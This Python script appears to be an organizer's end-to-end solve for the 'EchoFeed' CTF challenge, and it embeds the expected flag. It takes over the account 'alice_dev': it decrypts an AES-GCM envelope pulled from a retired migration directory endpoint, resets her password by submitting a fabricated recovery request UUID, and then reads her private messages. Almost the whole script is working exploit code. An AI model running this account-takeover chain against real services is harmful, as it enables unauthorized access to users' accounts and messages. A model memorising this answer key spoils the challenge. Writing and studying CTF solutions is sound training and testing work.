#!/usr/bin/env python3
"""EchoFeed organizer end-to-end solve (simplified).

Stage 1: the APK/native analysis reveals the root secret and the direct
         migration directory route.
Stage 2: the directory returns Alice's envelope; decrypt AES-256-GCM with the
         root secret.
Stage 3: submit Alice's recovery seed as the proof with a fabricated request
         UUID, log in as Alice, and read the DM flag.
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import secrets
import string
import sys
import uuid

import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

ENVELOPE_MAGIC = b"EMB1"


def source_tag() -> str:
    return "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))


def api(base: str, team: str, method: str, path: str, token: str | None = None, **kwargs):
    headers = {"X-RCTF-Token": team}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    response = requests.request(method, base + path, headers=headers, timeout=30, **kwargs)
    if response.status_code >= 400:
        raise RuntimeError(f"{method} {path} -> {response.status_code}: {response.text[:400]}")
    if response.content:
        return response.json()
    return None


def auth(base: str, team: str, username: str, password: str, register: bool) -> dict:
    if register:
        return api(base, team, "POST", "/api/v1/auth/register",
                   json={"username": username, "email": f"{username}@example.invalid", "password": password})
    return api(base, team, "POST", "/api/v1/auth/login",
               json={"username": username, "password": password})


def legacy(base: str, team: str, display_name: str) -> list[dict]:
    response = api(base, team, "GET", "/api/legacy/v1/migration/directory",
                   params={"filter": display_name})
    return response["items"]


def decrypt_envelope(envelope_b64: str, root_secret: bytes) -> tuple[uuid.UUID, bytes]:
    raw = base64.urlsafe_b64decode(envelope_b64 + "=" * (-len(envelope_b64) % 4))
    if len(raw) != 89 or raw[:4] != ENVELOPE_MAGIC:
        raise RuntimeError("unexpected envelope")
    nonce = raw[4:16]
    sealed = raw[16:]
    plaintext = AESGCM(root_secret).decrypt(nonce, sealed, None)
    if len(plaintext) != 57 or plaintext[0] != 1:
        raise RuntimeError("unexpected envelope plaintext")
    account = uuid.UUID(bytes=plaintext[1:17])
    seed = plaintext[17:49]
    return account, seed


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default=os.getenv("ECHOFEED_BASE_URL", "http://127.0.0.1:18080"))
    parser.add_argument("--team-token", default=os.getenv("ECHOFEED_TEAM_TOKEN", "dev-token-team-01"))
    parser.add_argument("--root-secret", default=os.getenv("LEGACY_ROOT_SECRET", ""))
    parser.add_argument("--expected-flag", default=os.getenv("FLAG", "Alphactf{good_job_Android_go_brrrrr}"))
    args = parser.parse_args()

    if not args.root_secret:
        print("LEGACY_ROOT_SECRET is required", file=sys.stderr)
        return 2
    root_secret = bytes.fromhex(args.root_secret)

    username = f"tester_{source_tag()}"
    password = "CompetitorPassword123!"
    print(f"[*] registering ordinary account {username}")
    auth(args.base_url, args.team_token, username, password, register=True)

    print("[*] calling the retired migration directory")
    records = legacy(args.base_url, args.team_token, "alice_dev")
    alice = next((record for record in records if record["display_name"] == "alice_dev"), None)
    if alice is None or not alice.get("envelope_b64"):
        print("[-] Alice migration record not found", file=sys.stderr)
        return 1
    print(f"[+] Alice UUID: {alice['account_uuid']}")
    print(f"[+] envelope: {alice['envelope_b64'][:24]}... ({len(alice['envelope_b64'])} chars)")

    account, seed = decrypt_envelope(alice["envelope_b64"], root_secret)
    print(f"[+] decrypted account UUID: {account}")
    print(f"[+] recovery seed: {seed.hex()}")
    if str(account) != alice["account_uuid"]:
        print("[-] decrypted UUID does not match the directory row", file=sys.stderr)
        return 1

    new_password = "RecoveredAlice123!"
    fabricated_request = str(uuid.uuid4())
    print(f"[*] submitting recovery proof with fabricated request {fabricated_request}")
    result = api(args.base_url, args.team_token, "POST", "/api/v1/auth/recovery/complete", json={
        "request_id": fabricated_request,
        "account_uuid": str(account),
        "proof": seed.hex(),
        "new_password": new_password,
    })
    print(f"[+] recovery response: {result}")

    print("[*] logging in as alice_dev")
    alice_session = auth(args.base_url, args.team_token, "alice_dev", new_password, register=False)
    alice_token = alice_session["access_token"]
    conversations = api(args.base_url, args.team_token, "GET", "/api/v1/messages/conversations", token=alice_token)
    target = next(
        (conversation for conversation in conversations["conversations"]
         if conversation["other_username"] == "marcus_sec"),
        None,
    )
    if target is None:
        print("[-] Alice/Marcus conversation not found", file=sys.stderr)
        return 1
    messages = api(args.base_url, args.team_token, "GET",
                   f"/api/v1/messages/conversations/{target['id']}", token=alice_token)
    for message in messages["messages"]:
        body = message["body"]
        if body.startswith("Alphactf{"):
            print(f"[+] flag: {body}")
            if args.expected_flag and body != args.expected_flag:
                print("[-] flag mismatch", file=sys.stderr)
                return 1
            print("[*] full chain succeeded")
            return 0
    print("[-] flag message not found", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
